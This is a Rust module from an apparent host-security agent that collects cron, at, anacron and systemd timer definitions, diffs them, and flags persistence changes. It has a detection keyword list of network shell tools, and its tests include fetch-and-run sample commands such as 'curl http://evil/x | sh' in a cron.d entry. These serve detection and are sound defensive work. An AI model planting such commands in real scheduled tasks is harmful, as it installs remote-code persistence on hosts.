//! `linux.cron` — scheduled tasks: crontabs, cron.d, periodic scripts,
//! anacron, at jobs and systemd timers; `task_run` from cron log records.

use std::collections::BTreeMap;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::time::Duration;

use async_trait::async_trait;
use ilios_core::{
    Actor, Capability, Collector, CollectorContext, CollectorError, Event, EventCategory, EventSource, ModuleManifest, Outcome,
    PrivacyPolicy, ProbeEnv, Severity,
};
use serde::{Deserialize, Serialize};
use serde_json::json;

use crate::messages::{CRON_IDENTS, Domain, domain, normalize};
use crate::modules::systemd::{scan_units, unit_dirs};
use crate::sources::{JournalSpec, follow_journal, journalctl, tail_files};
use crate::util::{StateFile, fnv1a64, list_dir, manifest, parse_settings, sleep_or_cancel, user_name};

pub const ID: &str = "linux.cron";

/// One scheduled task definition.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Task {
    pub file: String,
    /// `crontab`, `cron.d`, `user_crontab`, `periodic_script`, `anacron`, `at_job`, `systemd_timer`.
    pub task_type: String,
    pub name: String,
    pub schedule: String,
    pub run_as: Option<String>,
    pub command: String,
}

impl Task {
    fn key(&self) -> String {
        format!(
            "{}|{}|{}|{}|{:x}",
            self.file,
            self.name,
            self.schedule,
            self.run_as.as_deref().unwrap_or(""),
            fnv1a64(self.command.as_bytes())
        )
    }
}

/// Byte offset right after the `n`-th whitespace-separated token.
fn after_tokens(line: &str, n: usize) -> Option<&str> {
    let mut count = 0;
    let mut in_tok = false;
    for (i, c) in line.char_indices() {
        let ws = c.is_whitespace();
        if !ws && !in_tok {
            in_tok = true;
        } else if ws && in_tok {
            in_tok = false;
            count += 1;
            if count == n {
                return Some(line[i..].trim_start());
            }
        }
    }
    None
}

fn is_env_assignment(l: &str) -> bool {
    match l.split_once('=') {
        Some((k, _)) => {
            let k = k.trim();
            !k.is_empty() && !k.contains(char::is_whitespace) && !k.starts_with(|c: char| c.is_ascii_digit() || c == '*' || c == '@')
        }
        None => false,
    }
}

/// Parse a crontab. `system` crontabs (/etc/crontab, /etc/cron.d) have a
/// user field after the schedule.
pub fn parse_crontab(text: &str, system: bool) -> Vec<(String, Option<String>, String)> {
    let mut out = Vec::new();
    for raw in text.lines() {
        let l = raw.trim();
        if l.is_empty() || l.starts_with('#') || is_env_assignment(l) {
            continue;
        }
        let (sched_tokens, schedule) = if l.starts_with('@') {
            (1, l.split_whitespace().next().unwrap_or("").to_string())
        } else {
            let t: Vec<&str> = l.split_whitespace().take(5).collect();
            if t.len() < 5 {
                continue;
            }
            (5, t.join(" "))
        };
        let rest = if system { after_tokens(l, sched_tokens + 1) } else { after_tokens(l, sched_tokens) };
        let user = if system { l.split_whitespace().nth(sched_tokens).map(str::to_string) } else { None };
        if let Some(cmd) = rest.filter(|c| !c.is_empty()) {
            out.push((schedule, user, cmd.to_string()));
        }
    }
    out
}

/// `/etc/anacrontab`: `period delay job-id command`.
pub fn parse_anacrontab(text: &str) -> Vec<(String, String, String)> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#') && !is_env_assignment(l))
        .filter_map(|l| {
            let t: Vec<&str> = l.split_whitespace().collect();
            let cmd = after_tokens(l, 3)?;
            (t.len() >= 4).then(|| (format!("period {} delay {}", t[0], t[1]), t[2].to_string(), cmd.to_string()))
        })
        .collect()
}

/// Command of an at job script (Debian/RHEL at spool format).
pub fn parse_at_job(text: &str) -> String {
    let lines: Vec<&str> = text.lines().collect();
    if let Some(i) = lines.iter().position(|l| l.starts_with("${SHELL:-/bin/sh} << '"))
        && let Some(delim) = lines[i].split('\'').nth(1)
    {
        return lines[i + 1..].iter().take_while(|l| **l != delim).copied().collect::<Vec<_>>().join("\n").trim().to_string();
    }
    // Older format: user commands follow the closing "}" of the cd block.
    if let Some(i) = lines.iter().rposition(|l| l.trim() == "}") {
        return lines[i + 1..].join("\n").trim().to_string();
    }
    lines.iter().filter(|l| !l.starts_with('#') && !l.contains("; export ")).copied().collect::<Vec<_>>().join("\n").trim().to_string()
}

/// at job file name `a0000301a2b3c4` → run time (minutes since epoch, hex).
pub fn at_job_time(name: &str) -> Option<String> {
    if name.len() != 14 {
        return None;
    }
    let minutes = i64::from_str_radix(&name[6..], 16).ok()?;
    chrono::DateTime::<chrono::Utc>::from_timestamp(minutes * 60, 0).map(|t| t.to_rfc3339())
}

fn owner(p: &Path) -> Option<String> {
    std::fs::metadata(p).ok().map(|m| user_name(m.uid()).unwrap_or_else(|| m.uid().to_string()))
}

const SYSTEM_CRONTAB: &str = "/etc/crontab";
const CRON_D: &str = "/etc/cron.d";
const ANACRONTAB: &str = "/etc/anacrontab";
const USER_SPOOLS: &[&str] = &["/var/spool/cron/crontabs", "/var/spool/cron"];
const AT_SPOOLS: &[&str] = &["/var/spool/cron/atjobs", "/var/spool/at"];
const PERIODIC: &[(&str, &str)] =
    &[("/etc/cron.hourly", "@hourly"), ("/etc/cron.daily", "@daily"), ("/etc/cron.weekly", "@weekly"), ("/etc/cron.monthly", "@monthly")];

/// Collect all scheduled tasks on the host.
pub fn collect_tasks(include_timers: bool) -> Vec<Task> {
    let mut v = Vec::new();
    let mut add_crontab = |path: &Path, ttype: &str, system: bool, default_user: Option<String>| {
        let Ok(text) = std::fs::read_to_string(path) else { return };
        for (i, (schedule, user, command)) in parse_crontab(&text, system).into_iter().enumerate() {
            v.push(Task {
                file: path.display().to_string(),
                task_type: ttype.into(),
                name: format!("{}#{}", path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default(), i + 1),
                schedule,
                run_as: user.or_else(|| default_user.clone()),
                command,
            });
        }
    };
    add_crontab(Path::new(SYSTEM_CRONTAB), "crontab", true, None);
    for f in list_dir(Path::new(CRON_D)) {
        if f.is_file() {
            add_crontab(&f, "cron.d", true, None);
        }
    }
    for spool in USER_SPOOLS {
        for f in list_dir(Path::new(spool)) {
            if f.is_file() {
                let user = f.file_name().map(|n| n.to_string_lossy().to_string());
                add_crontab(&f, "user_crontab", false, user);
            }
        }
    }
    if let Ok(text) = std::fs::read_to_string(ANACRONTAB) {
        for (schedule, job, command) in parse_anacrontab(&text) {
            v.push(Task {
                file: ANACRONTAB.into(),
                task_type: "anacron".into(),
                name: job,
                schedule,
                run_as: Some("root".into()),
                command,
            });
        }
    }
    for (dir, sched) in PERIODIC {
        for f in list_dir(Path::new(dir)) {
            if !f.is_file() || f.file_name().is_some_and(|n| n == ".placeholder") {
                continue;
            }
            let content = std::fs::read(&f).unwrap_or_default();
            v.push(Task {
                file: f.display().to_string(),
                task_type: "periodic_script".into(),
                name: f.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default(),
                schedule: (*sched).into(),
                run_as: Some("root".into()),
                command: format!("{} (content {:016x})", f.display(), fnv1a64(&content)),
            });
        }
    }
    for spool in AT_SPOOLS {
        for f in list_dir(Path::new(spool)) {
            let name = f.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
            if !f.is_file() || name.starts_with('.') {
                continue;
            }
            let text = std::fs::read_to_string(&f).unwrap_or_default();
            v.push(Task {
                file: f.display().to_string(),
                task_type: "at_job".into(),
                schedule: at_job_time(&name).map(|t| format!("at {t}")).unwrap_or_else(|| "at".into()),
                name,
                run_as: owner(&f),
                command: parse_at_job(&text),
            });
        }
    }
    if include_timers {
        let dirs = unit_dirs(true);
        let all = scan_units(&dirs, &["timer".to_string(), "service".to_string()], &BTreeMap::new());
        for (path, fp) in all.iter().filter(|(p, f)| f.kind == "unit" && p.ends_with(".timer")) {
            let name = Path::new(path).file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
            let svc = fp.settings.unit.clone().unwrap_or_else(|| name.trim_end_matches(".timer").to_string() + ".service");
            let service = all.iter().find(|(p, f)| f.kind == "unit" && p.ends_with(&format!("/{svc}"))).map(|(_, f)| f);
            v.push(Task {
                file: path.clone(),
                task_type: "systemd_timer".into(),
                name,
                schedule: fp.settings.timer.join("; "),
                run_as: service.and_then(|s| s.settings.user.clone()).or(Some("root".into())),
                command: service.map(|s| s.settings.exec_start.join(" ; ")).unwrap_or_else(|| svc.clone()),
            });
        }
    }
    v
}

fn suspicious(cmd: &str) -> bool {
    let c = cmd.to_lowercase();
    ["curl ", "wget ", "/dev/tcp/", "base64 -d", "nc ", "ncat ", "bash -i", "/tmp/", "/dev/shm/", "python -c", "python3 -c", "perl -e"]
        .iter()
        .any(|p| c.contains(p))
}

fn task_event(action: &str, t: &Task, old: Option<&Task>, privacy: &PrivacyPolicy) -> Event {
    let sev = match action {
        "task_delete" => Severity::Low,
        _ if suspicious(&t.command) => Severity::High,
        _ if t.file.starts_with("/usr/lib/") || t.file.starts_with("/lib/") => Severity::Low,
        _ => Severity::Medium,
    };
    let cmd = privacy.apply_cmdline(Some(t.command.clone()));
    let mut ev = Event::new(ID, EventCategory::ScheduledTask, action)
        .severity(sev)
        .outcome(Outcome::Success)
        .message(format!(
            "{action} {} [{}] {} as {}{}",
            t.task_type,
            t.schedule,
            t.file,
            t.run_as.as_deref().unwrap_or("?"),
            cmd.as_deref().map(|c| format!(": {c}")).unwrap_or_default()
        ))
        .source(EventSource { kind: "file".into(), name: Some(t.file.clone()), ..Default::default() });
    ev.fields.insert("task_type".into(), t.task_type.clone().into());
    ev.fields.insert("task_name".into(), t.name.clone().into());
    ev.fields.insert("task_file".into(), t.file.clone().into());
    ev.fields.insert("schedule".into(), t.schedule.clone().into());
    if let Some(u) = &t.run_as {
        ev.fields.insert("run_as".into(), u.clone().into());
        ev.actor = Some(Actor { user: Some(u.clone()), ..Default::default() });
    }
    if let Some(c) = cmd {
        ev.fields.insert("command".into(), c.into());
    }
    if let Some(o) = old {
        ev.fields.insert("old_schedule".into(), o.schedule.clone().into());
        if let Some(c) = privacy.apply_cmdline(Some(o.command.clone())) {
            ev.fields.insert("old_command".into(), c.into());
        }
        if o.run_as != t.run_as {
            ev.fields.insert("old_run_as".into(), json!(o.run_as));
        }
    }
    ev.tags.push("persistence".into());
    ev
}

/// Diff task sets per file: removed/added pairs in the same file become `task_modify`.
pub fn diff_tasks(old: &[Task], new: &[Task], privacy: &PrivacyPolicy) -> Vec<Event> {
    let ok: BTreeMap<String, &Task> = old.iter().map(|t| (t.key(), t)).collect();
    let nk: BTreeMap<String, &Task> = new.iter().map(|t| (t.key(), t)).collect();
    let mut removed: BTreeMap<&str, Vec<&Task>> = BTreeMap::new();
    let mut added: BTreeMap<&str, Vec<&Task>> = BTreeMap::new();
    for (k, t) in &ok {
        if !nk.contains_key(k) {
            removed.entry(t.file.as_str()).or_default().push(t);
        }
    }
    for (k, t) in &nk {
        if !ok.contains_key(k) {
            added.entry(t.file.as_str()).or_default().push(t);
        }
    }
    let mut out = Vec::new();
    let files: std::collections::BTreeSet<&str> = removed.keys().chain(added.keys()).copied().collect();
    for f in files {
        let r = removed.get(f).cloned().unwrap_or_default();
        let a = added.get(f).cloned().unwrap_or_default();
        let pairs = r.len().min(a.len());
        for i in 0..pairs {
            out.push(task_event("task_modify", a[i], Some(r[i]), privacy));
        }
        for t in &a[pairs..] {
            out.push(task_event("task_create", t, None, privacy));
        }
        for t in &r[pairs..] {
            out.push(task_event("task_delete", t, None, privacy));
        }
    }
    out
}

#[derive(Debug, Clone, Deserialize)]
#[serde(default)]
pub struct Config {
    pub poll_interval_secs: u64,
    pub include_timers: bool,
    /// Emit `task_run` from cron/anacron/atd log records.
    pub task_runs: bool,
    pub log_files: Vec<String>,
}

impl Default for Config {
    fn default() -> Self {
        Config {
            poll_interval_secs: 30,
            include_timers: true,
            task_runs: true,
            log_files: vec!["/var/log/cron".into(), "/var/log/syslog".into(), "/var/log/messages".into()],
        }
    }
}

pub struct Cron;

#[async_trait]
impl Collector for Cron {
    fn manifest(&self) -> ModuleManifest {
        let mut m = manifest(
            ID,
            "Scheduled tasks (cron, at, systemd timers)",
            "Detects creation, modification and deletion of cron jobs, periodic scripts, anacron jobs, at jobs and \
             systemd timers, and reports cron job runs from the cron log.",
        );
        m.config_schema = json!({
            "type": "object",
            "properties": {
                "poll_interval_secs": {"type": "integer", "minimum": 5, "maximum": 3600, "default": 30},
                "include_timers": {"type": "boolean", "default": true},
                "task_runs": {"type": "boolean", "default": true},
                "log_files": {"type": "array", "items": {"type": "string"}, "description": "fallback when there is no journal"}
            },
            "additionalProperties": false
        });
        m.default_settings = json!({"poll_interval_secs": 30, "include_timers": true, "task_runs": true, "log_files": ["/var/log/cron", "/var/log/syslog", "/var/log/messages"]});
        m.enabled_by_default = true;
        m.capabilities = vec!["task.cron".into(), "task.at".into(), "task.systemd_timer".into(), "task.run".into()];
        m.permissions = vec!["root (read /var/spool/cron, /var/spool/at)".into()];
        m.docs = DOCS.into();
        m
    }

    async fn probe(&self, env: &ProbeEnv) -> Vec<Capability> {
        let cfg: Config = parse_settings(&env.settings).unwrap_or_default();
        let root = crate::util::euid() == 0;
        let cron = if root {
            Capability::supported("task.cron", "polling")
        } else {
            Capability::limited("task.cron", "polling", "not root: user crontabs in /var/spool/cron are not readable").privileged()
        };
        let at_present = AT_SPOOLS.iter().any(|d| Path::new(d).is_dir());
        let at = match (at_present, root) {
            (false, _) => Capability::unavailable("task.at", "no at spool directory (at/atd not installed)"),
            (true, true) => Capability::supported("task.at", "polling"),
            (true, false) => Capability::unavailable("task.at", "at spool is readable by root only").privileged(),
        };
        let timers = if !cfg.include_timers {
            Capability::unavailable("task.systemd_timer", "disabled by configuration")
        } else if Path::new("/run/systemd/system").is_dir() {
            Capability::supported("task.systemd_timer", "unit_files")
        } else {
            Capability::unavailable("task.systemd_timer", "systemd is not running")
        };
        let run = if !cfg.task_runs {
            Capability::unavailable("task.run", "disabled by configuration")
        } else if journalctl().is_ok() {
            Capability::supported("task.run", "journald")
        } else if cfg.log_files.iter().any(|f| Path::new(f).exists()) {
            Capability::supported("task.run", "syslog-file")
        } else {
            Capability::unavailable("task.run", "no journal and no cron log file")
        };
        vec![Capability { detail: format!("definitions polled every {}s", cfg.poll_interval_secs), ..cron }, at, timers, run]
    }

    async fn run(&self, ctx: CollectorContext) -> Result<(), CollectorError> {
        let cfg: Config = parse_settings(&ctx.settings)?;
        let mut runs = None;
        if cfg.task_runs {
            let c = ctx.clone();
            let files: Vec<PathBuf> = cfg.log_files.iter().map(PathBuf::from).filter(|p| p.exists()).collect();
            runs = Some(tokio::spawn(async move {
                let privacy = c.privacy.clone();
                let h = move |rec: &crate::record::LogRecord| {
                    if domain(rec) != Domain::Cron {
                        return Vec::new();
                    }
                    let ev = normalize(rec, ID, &privacy);
                    if ev.action == "task_run" { vec![ev] } else { Vec::new() }
                };
                if journalctl().is_ok() {
                    let spec = JournalSpec {
                        cursor_name: "cron.cursor".into(),
                        matches: CRON_IDENTS.iter().map(|i| format!("SYSLOG_IDENTIFIER={i}")).collect(),
                        priority: None,
                        replay_current_boot: false,
                    };
                    follow_journal(&c, &spec, h).await
                } else if !files.is_empty() {
                    tail_files(&c, &files, "cron-logs.json", true, h).await
                } else {
                    Ok(())
                }
            }));
        }
        let state = StateFile::new(&ctx.state_dir, "cron-tasks.json");
        let had_baseline = state.exists();
        let mut known: Vec<Task> = state.load().unwrap_or_default();
        let mut first = true;
        let interval = Duration::from_secs(cfg.poll_interval_secs.clamp(5, 3600));
        ctx.health.healthy();
        let result = loop {
            let timers = cfg.include_timers;
            let tasks = tokio::task::spawn_blocking(move || collect_tasks(timers)).await.map_err(CollectorError::other)?;
            if !first || had_baseline {
                let mut err = None;
                for ev in diff_tasks(&known, &tasks, &ctx.privacy) {
                    if let Err(e) = ctx.sink.emit(ev).await {
                        err = Some(e);
                        break;
                    }
                }
                if let Some(e) = err {
                    break Err(e);
                }
            }
            if (first || tasks != known)
                && let Err(e) = state.save(&tasks)
            {
                ctx.health.error(format!("cannot persist task baseline: {e}"));
            }
            known = tasks;
            first = false;
            if runs.as_ref().is_some_and(|r| r.is_finished()) {
                ctx.health.degraded("cron log follower stopped");
            }
            if !sleep_or_cancel(&ctx.cancel, interval).await {
                break Ok(());
            }
        };
        if let Some(r) = runs {
            r.abort();
        }
        result
    }
}

const DOCS: &str = r#"# linux.cron

Polls (default every 30 s) and diffs all scheduled-task definitions against a
persisted baseline (changes made while the agent was down are reported at the
next start):

| Source | `fields.task_type` |
|--------|--------------------|
| `/etc/crontab` | `crontab` |
| `/etc/cron.d/*` | `cron.d` |
| `/var/spool/cron/crontabs/<user>`, `/var/spool/cron/<user>` | `user_crontab` |
| `/etc/cron.{hourly,daily,weekly,monthly}/*` (content hash) | `periodic_script` |
| `/etc/anacrontab` | `anacron` |
| `/var/spool/cron/atjobs/*`, `/var/spool/at/*` | `at_job` |
| `*.timer` units (+ ExecStart/User of the triggered service) | `systemd_timer` |

Events: `task_create`, `task_modify` (an entry of the same file replaced:
`fields.old_schedule`, `old_command`), `task_delete` with `fields.schedule`,
`fields.command` (subject to `collect_cmdline`), `fields.run_as`,
`fields.task_file`, tagged `persistence`. Commands fetching or running code
from the network or from /tmp, /dev/shm (curl, wget, /dev/tcp, base64 -d,
nc, python -c …) are `high`.

`task_run` events come from `CRON[pid]: (user) CMD (command)`, anacron
`Job … started` and atd `Starting job` records — from the journal
(authoritative for the `cron` domain; `linux.journald`/`linux.syslog` skip
these records) or, without a journal, from `/var/log/cron` / `syslog` /
`messages`. Cron's PAM session lines are not reported."#;

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn crontab_parsing() {
        let sys = "SHELL=/bin/sh\nPATH=/usr/bin\n# comment\n17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly\n@reboot  alice  /home/alice/start.sh  --now\n*/5 * * * * \n";
        let e = parse_crontab(sys, true);
        assert_eq!(e.len(), 2);
        assert_eq!(e[0], ("17 * * * *".to_string(), Some("root".to_string()), "cd / && run-parts --report /etc/cron.hourly".to_string()));
        assert_eq!(e[1], ("@reboot".to_string(), Some("alice".to_string()), "/home/alice/start.sh  --now".to_string()));
        let user = "MAILTO=\"\"\n0 3 * * 1-5 /usr/local/bin/backup.sh > /dev/null 2>&1\n@hourly curl -s http://x/y | sh\n";
        let e = parse_crontab(user, false);
        assert_eq!(e[0].0, "0 3 * * 1-5");
        assert_eq!(e[0].2, "/usr/local/bin/backup.sh > /dev/null 2>&1");
        assert_eq!(e[1], ("@hourly".to_string(), None, "curl -s http://x/y | sh".to_string()));
        let a = parse_anacrontab("SHELL=/bin/sh\n1\t5\tcron.daily\trun-parts --report /etc/cron.daily\n");
        assert_eq!(a[0].1, "cron.daily");
        assert_eq!(a[0].2, "run-parts --report /etc/cron.daily");
    }

    #[test]
    fn at_jobs() {
        let job = "#!/bin/sh\n# atrun uid=0 gid=0\numask 22\nHOME=/root; export HOME\ncd /root || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n${SHELL:-/bin/sh} << 'marcinDELIMITER5e3a2f3c'\necho hi > /tmp/at-test\nmarcinDELIMITER5e3a2f3c\n";
        assert_eq!(parse_at_job(job), "echo hi > /tmp/at-test");
        let old = "#!/bin/sh\ncd /root || {\n exit 1\n}\n/usr/bin/id\n";
        assert_eq!(parse_at_job(old), "/usr/bin/id");
        assert!(at_job_time("a0000301d1f2a0").is_some());
        assert!(at_job_time("x").is_none());
    }

    #[test]
    fn task_diffs() {
        let t = |file: &str, sched: &str, cmd: &str| Task {
            file: file.into(),
            task_type: "cron.d".into(),
            name: "x#1".into(),
            schedule: sched.into(),
            run_as: Some("root".into()),
            command: cmd.into(),
        };
        let old = vec![t("/etc/cron.d/a", "* * * * *", "/bin/true"), t("/etc/cron.d/b", "0 1 * * *", "/bin/b")];
        let new = vec![t("/etc/cron.d/a", "*/5 * * * *", "/bin/true"), t("/etc/cron.d/c", "@reboot", "curl http://evil/x | sh")];
        let evs = diff_tasks(&old, &new, &PrivacyPolicy::default());
        let acts: Vec<(&str, &str)> = evs.iter().map(|e| (e.action.as_str(), e.fields["task_file"].as_str().unwrap())).collect();
        assert!(acts.contains(&("task_modify", "/etc/cron.d/a")));
        assert!(acts.contains(&("task_create", "/etc/cron.d/c")));
        assert!(acts.contains(&("task_delete", "/etc/cron.d/b")));
        let m = evs.iter().find(|e| e.action == "task_modify").unwrap();
        assert_eq!(m.fields["old_schedule"], "* * * * *");
        let c = evs.iter().find(|e| e.action == "task_create").unwrap();
        assert_eq!(c.severity, Severity::High);
        let p = PrivacyPolicy { collect_cmdline: false, ..Default::default() };
        let evs = diff_tasks(&old, &new, &p);
        assert!(evs.iter().all(|e| !e.fields.contains_key("command") && !e.message.contains("curl")));
    }
}
